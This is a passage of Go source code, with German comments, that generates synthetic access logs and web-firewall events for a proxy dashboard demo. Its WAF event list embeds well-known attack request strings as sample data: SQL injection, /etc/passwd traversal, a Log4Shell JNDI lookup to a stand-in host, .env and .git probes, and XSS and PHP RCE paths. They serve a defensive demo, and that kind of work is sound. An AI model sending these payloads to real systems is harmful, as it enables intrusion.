				referer = "https://outlook.office.com/"
			}
		}
	}
	// Ein Land pro Adresse (wie GeoIP), auch wo PHP zwei kennt.
	if c, ok := t.countries[ip]; ok {
		country = c
	}

	path := route.path
	if strings.IndexByte(path, '{') >= 0 {
		path = g.expand(t, r, path, user)
	}
	status, bytes, page := route.status, route.bytes, route.page
	if status == 304 && r.IntN(4) == 0 {
		status, bytes = 200, 80_000+r.Int64N(560_001)
	}
	if bytes > 0 {
		bytes = int64(math.Round(float64(bytes) * demoUniform(r, 0.6, 1.4)))
	}
	dur := math.Round((route.ms*demoUniform(r, 0.5, 1.8)+demoUniform(r, 0.2, 2.0))*10) / 10
	if domain == "paperless.muster.example" && ts >= g.outageFrom && ts < g.outageTo {
		status, bytes, page = 502, 2140, false
		dur = math.Round(demoUniform(r, 0.4, 2.5)*10) / 10
	}
	if page && referer == "" && r.IntN(3) == 0 {
		referer = "https://" + domain + "/"
	}
	bytesIn := 180 + r.Int64N(721)
	if route.bytesIn > 0 {
		bytesIn = int64(math.Round(float64(route.bytesIn) * demoUniform(r, 0.5, 1.6)))
	}
	info := t.ua[ua]
	*row = RequestRow{
		Host: domain, Method: route.method, Path: path, Proto: proto, Status: status, Bytes: bytes, BytesIn: bytesIn,
		DurationMS: demoSeconds(dur) * 1000, IP: ip, Country: country, Client: info.client, IsBot: info.bot, UA: ua, Referer: referer,
		IsPage: isPageView(route.method, status, demoContentType(page, status, path), path),
	}
}

// expand setzt Benutzer, Nummern, Tokens, Icons und Hashes in den Pfad ein.
func (g *demoTraffic) expand(t *demoTables, r *rand.Rand, path, user string) string {
	if user == "" {
		user = "a.schmidt"
	}
	var b strings.Builder
	for {
		i := strings.IndexByte(path, '{')
		if i < 0 {
			b.WriteString(path)
			return b.String()
		}
		j := strings.IndexByte(path[i:], '}')
		if j < 0 {
			b.WriteString(path)
			return b.String()
		}
		b.WriteString(path[:i])
		switch path[i+1 : i+j] {
		case "user":
			b.WriteString(user)
		case "n":
			b.WriteString(strconv.Itoa(120 + r.IntN(4771)))
		case "token":
			b.WriteString(demoShareTokens[r.IntN(len(demoShareTokens))])
		case "icon":
			b.WriteString(demoIcons[r.IntN(len(demoIcons))])
		case "hash":
			b.WriteString(t.hashes[r.IntN(len(t.hashes))])
		}
		path = path[i+j+1:]
	}
}

// demoSeconds: Sekundenwert, der mal 1000 genau ms ergibt (so übersteht die Dauer die Log-Zeile unverändert).
func demoSeconds(ms float64) float64 {
	d := ms / 1000
	if d*1000 == ms {
		return d
	}
	up, down := d, d
	for range 8 {
		up, down = math.Nextafter(up, math.Inf(1)), math.Nextafter(down, math.Inf(-1))
		if up*1000 == ms {
			return up
		}
		if down*1000 == ms {
			return down
		}
	}
	return d
}

// demoContentType: Content-Type der Antwort; HTML nur für Seiten und Fehlerseiten, 304 ohne.
func demoContentType(page bool, status int, path string) string {
	switch {
	case status == 304 || status >= 300 && status < 400:
		return ""
	case page || status >= 400:
		return "text/html; charset=utf-8"
	case status == 207:
		return "application/xml; charset=utf-8"
	}
	name := path[strings.LastIndexByte(path, '/')+1:]
	if i := strings.LastIndexByte(name, '.'); i >= 0 {
		switch name[i:] {
		case ".js":
			return "text/javascript; charset=utf-8"
		case ".css":
			return "text/css; charset=utf-8"
		case ".png":
			return "image/png"
		case ".ico":
			return "image/x-icon"
		case ".txt":
			return "text/plain; charset=utf-8"
		case ".pdf":
			return "application/pdf"
		case ".xlsx":
			return "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet"
		}
	}
	switch {
	case strings.HasSuffix(path, "/download"):
		return "application/zip"
	case strings.HasSuffix(path, "/preview") || strings.HasSuffix(path, "/thumb/") || strings.HasSuffix(path, "/preview/") || strings.HasPrefix(path, "/core/preview") || strings.HasPrefix(path, "/api/camera_proxy/"):
		return "image/jpeg"
	case strings.HasSuffix(path, "/git-upload-pack"):
		return "application/x-git-upload-pack-result"
	case strings.HasSuffix(path, "/git-receive-pack"):
		return "application/x-git-receive-pack-result"
	case strings.HasSuffix(path, "/info/refs"):
		return "application/x-git-upload-pack-advertisement"
	}
	return "application/json"
}

// demoAccessLine: eine Zeile des Caddy-Access-Logs in der Reihenfolge, in der Caddy sie schreibt.
type demoAccessLine struct {
	Level   string  `json:"level"`
	TS      float64 `json:"ts"`
	Logger  string  `json:"logger"`
	Msg     string  `json:"msg"`
	Request struct {
		RemoteIP   string              `json:"remote_ip"`
		RemotePort string              `json:"remote_port"`
		ClientIP   string              `json:"client_ip"`
		Proto      string              `json:"proto"`
		Method     string              `json:"method"`
		Host       string              `json:"host"`
		URI        string              `json:"uri"`
		Headers    map[string][]string `json:"headers"`
	} `json:"request"`
	BytesRead   int64               `json:"bytes_read"`
	UserID      string              `json:"user_id"`
	Duration    float64             `json:"duration"`
	Size        int64               `json:"size"`
	Status      int                 `json:"status"`
	RespHeaders map[string][]string `json:"resp_headers"`
}

// demoLogLine: eine Caddy-Access-Log-Zeile (JSON), aus der parseLogLine wieder genau diese Zeile macht.
func demoLogLine(r RequestRow) []byte {
	var l demoAccessLine
	l.Level, l.Logger, l.Msg = "info", "http.log.access.log0", "handled request"
	// Halbe Millisekunde dazu: parseLogLine schneidet ts*1000 ab, so bleibt es dieselbe Millisekunde.
	l.TS = (float64(r.TS) + 0.5) / 1000
	l.Request.RemoteIP, l.Request.ClientIP = r.IP, r.IP
	l.Request.RemotePort = strconv.FormatInt(32768+(r.TS%28000+r.ID%997)%28000, 10)
	l.Request.Proto, l.Request.Method, l.Request.Host, l.Request.URI = r.Proto, r.Method, r.Host, r.Path
	l.Request.Headers = map[string][]string{"User-Agent": {r.UA}}
	if r.Referer != "" {
		l.Request.Headers["Referer"] = []string{r.Referer}
	}
	l.BytesRead, l.Size, l.Status = r.BytesIn, r.Bytes, r.Status
	l.Duration = demoSeconds(r.DurationMS)
	l.RespHeaders = map[string][]string{"Server": {"Caddy"}}
	if ct := demoContentType(r.IsPage, r.Status, r.Path); ct != "" {
		l.RespHeaders["Content-Type"] = []string{ct}
	}
	b, _ := json.Marshal(l)
	return b
}

// demoCountries: Land jeder Adresse, die der Generator benutzt (für den GeoIP-Cache der Demo).
func demoCountries() map[string]string {
	t := demoTab()
	out := make(map[string]string, len(t.countries))
	for ip, c := range t.countries {
		out[ip] = c
	}
	return out
}

// --- Web-Firewall --------------------------------------------------------

// demoWafAttack: Treffer des CRS; hostIDs nil = jeder Host mit WAF. score/detection/minParanoia werden berechnet.
type demoWafAttack struct {
	w                             int
	method, path                  string
	rules                         []WafRule
	hostIDs                       []int64
	score, detection, minParanoia int
}

// demoCRSRule: Regel im Format des WAF-Protokolls (Schwere groß, data nur aus erlaubten Stellen).
func demoCRSRule(id int, msg, severity, target string, paranoia int, data string) WafRule {
	r := WafRule{ID: id, Msg: msg, Severity: strings.ToUpper(severity), Target: target, Paranoia: paranoia}
	if wafDataAllowed(target) {
		r.Data = truncate(data, wafMaxDataLen)
	}
	return r
}

var demoWafAttackList = []demoWafAttack{
	{w: 5, method: "GET", path: "/?id=1%27%20UNION%20SELECT%20NULL,NULL,NULL--", rules: []WafRule{
		demoCRSRule(942100, "SQL Injection Attack Detected via libinjection", "critical", "ARGS:id", 1, "1'U"),
		demoCRSRule(942190, "Detects MSSQL code execution and information gathering attempts", "critical", "ARGS:id", 1, ""),
	}},
	{w: 5, method: "GET", path: "/index.php?file=../../../../etc/passwd", rules: []WafRule{
		demoCRSRule(930100, "Path Traversal Attack (/../) or (/.. /)", "critical", "ARGS:file", 1, "../"),
		demoCRSRule(930120, "OS File Access Attempt", "critical", "ARGS:file", 1, "etc/passwd"),
		demoCRSRule(932160, "Remote Command Execution: Unix Shell Code Found", "critical", "ARGS:file", 1, ""),
	}},
	{w: 3, method: "GET", path: "/?x=${jndi:ldap://203.0.113.66:1389/a}", rules: []WafRule{
		demoCRSRule(944150, "Potential Remote Command Execution: Log4j / Log4shell", "critical", "ARGS:x", 1, "${jndi:ldap:"),
	}},
	{w: 6, method: "GET", path: "/", rules: []WafRule{
		demoCRSRule(913100, "Found User-Agent associated with security scanner", "critical", "REQUEST_HEADERS:User-Agent", 1, "nuclei"),
	}},
	{w: 6, method: "GET", path: "/.env", rules: []WafRule{
		demoCRSRule(930130, "Restricted File Access Attempt", "critical", "REQUEST_FILENAME", 1, "/.env"),
	}},
	{w: 3, method: "GET", path: "/.git/config", rules: []WafRule{
		demoCRSRule(930130, "Restricted File Access Attempt", "critical", "REQUEST_FILENAME", 1, "/.git/"),
	}},
	{w: 3, method: "POST", path: "/cgi-bin/luci/;stok=/locale?form=country", rules: []WafRule{
		demoCRSRule(932100, "Remote Command Execution: Unix Command Injection", "critical", "ARGS:country", 1, ";wget"),
		demoCRSRule(932105, "Remote Command Execution: Unix Command Injection", "critical", "ARGS:country", 1, ""),
	}},
	{w: 2, method: "GET", path: "/index.php?s=/Index/\\think\\app/invokefunction&function=call_user_func_array", rules: []WafRule{
		demoCRSRule(933160, "PHP Injection Attack: High-Risk PHP Function Call Found", "critical", "ARGS:function", 1, "call_user_func_array"),
		demoCRSRule(933150, "PHP Injection Attack: High-Risk PHP Function Name Found", "critical", "ARGS:function", 1, ""),
	}},
	{w: 3, method: "GET", path: "/search?term=%3Cscript%3Ealert(document.cookie)%3C/script%3E", hostIDs: []int64{4}, rules: []WafRule{
		demoCRSRule(941100, "XSS Attack Detected via libinjection", "critical", "ARGS:term", 1, "XSS data"),
		demoCRSRule(941110, "XSS Filter - Category 1: Script Tag Vector", "critical", "ARGS:term", 1, ""),
		demoCRSRule(941160, "NoScript XSS InjectionChecker: HTML Injection", "critical", "ARGS:term", 1, ""),
	}},
	{w: 2, method: "PROPFIND", path: "/", hostIDs: []int64{4, 6}, rules: []WafRule{
		demoCRSRule(911100, "Method is not allowed by policy", "critical", "REQUEST_METHOD", 1, "PROPFIND"),
	}},
	{w: 2, method: "GET", path: "/", rules: []WafRule{
		demoCRSRule(920320, "Missing User Agent Header", "notice", "REQUEST_HEADERS", 2, ""),
	}},
	// Fehlalarme der Hosts, die nur erkennen.
	{w: 3, method: "PUT", path: "/api/v1/repos/muster/website/contents/docs/setup.md", hostIDs: []int64{3}, rules: []WafRule{
		demoCRSRule(941160, "NoScript XSS InjectionChecker: HTML Injection", "critical", "ARGS:json.content", 1, "<details"),
	}},
	{w: 3, method: "GET", path: "/api/documents/?query=rechnung%20%26%20mahnung%20(2026)", hostIDs: []int64{5}, rules: []WafRule{
		demoCRSRule(942432, "Restricted SQL Character Anomaly Detection (args): # of special characters exceeded (2)", "warning", "ARGS:query", 2, "&"),
	}},
}

var demoCRSPoints = map[string]int{"CRITICAL": 5, "ERROR": 4, "WARNING": 3, "NOTICE": 2}

// demoWafHosts: Hosts 1–7 der Core-Demo mit WAF-Modus.
var demoWafHosts = map[int64]struct{ domain, mode string }{
	1: {"nextcloud.muster.example", "block"}, 2: {"vault.muster.example", "block"}, 3: {"git.muster.example", "detect"},
	4: {"wiki.muster.example", "block"}, 5: {"paperless.muster.example", "detect"}, 6: {"status.muster.example", "block"},
	7: {"home.muster.example", "detect"},
}

// wafEvent: der Treffer eines 7-Minuten-Slots, in etwa einem Drittel der Slots.
func (g *demoTraffic) wafEvent(t *demoTables, slot int64) (WafEvent, bool) {
	if demoHash01(demoSaltWafHit, uint64(slot)) > 0.36 {
		return WafEvent{}, false
	}
	r := demoRng(demoSaltWaf, uint64(slot))
	a := t.waf[demoPickIndex(r, t.wafCum)]
	var hostID int64
	if a.hostIDs != nil {
		hostID = a.hostIDs[r.IntN(len(a.hostIDs))]
	} else {
		hostID, _ = strconv.ParseInt(t.wafHosts.pick(r), 10, 64)
	}
	var ip string
	if a.hostIDs != nil && (hostID == 3 || hostID == 5) { // Fehlalarm eines Mitarbeiters
		ip = "198.51.100.41"
		if hostID == 3 {
			ip = "198.51.100.92"
		}
	} else {
		ip = demoScanners[r.IntN(len(demoScanners))].ip
	}
	host := demoWafHosts[hostID]
	action := wafActionDetected
	if host.mode == "block" && a.score >= 5 {
		action = wafActionBlocked
	}
	return WafEvent{
		ID: slot - 4_000_000, TS: slot*demoWafSlotMs + r.Int64N(demoWafSlotMs), HostID: hostID, Host: host.domain,
		IP: ip, Country: t.countries[ip], Method: a.method, Path: a.path, Score: a.score, Action: action,
		Rules: slices.Clone(a.rules), DetectionScore: a.detection, MinParanoia: a.minParanoia, BlockParanoia: 1,
	}, true
}

// wafEvents: WAF-Treffer mit TS in [fromMs, toMs), wie wafEventsBetween, aber älteste zuerst.
func (g *demoTraffic) wafEvents(fromMs, toMs int64) []WafEvent {
	if toMs <= fromMs {
		return nil
	}
	t := demoTab()
	var out []WafEvent
	for slot := fromMs / demoWafSlotMs; slot <= (toMs-1)/demoWafSlotMs; slot++ {
		if ev, ok := g.wafEvent(t, slot); ok && ev.TS >= fromMs && ev.TS < toMs {
			out = append(out, ev)
		}
	}
	return out
}
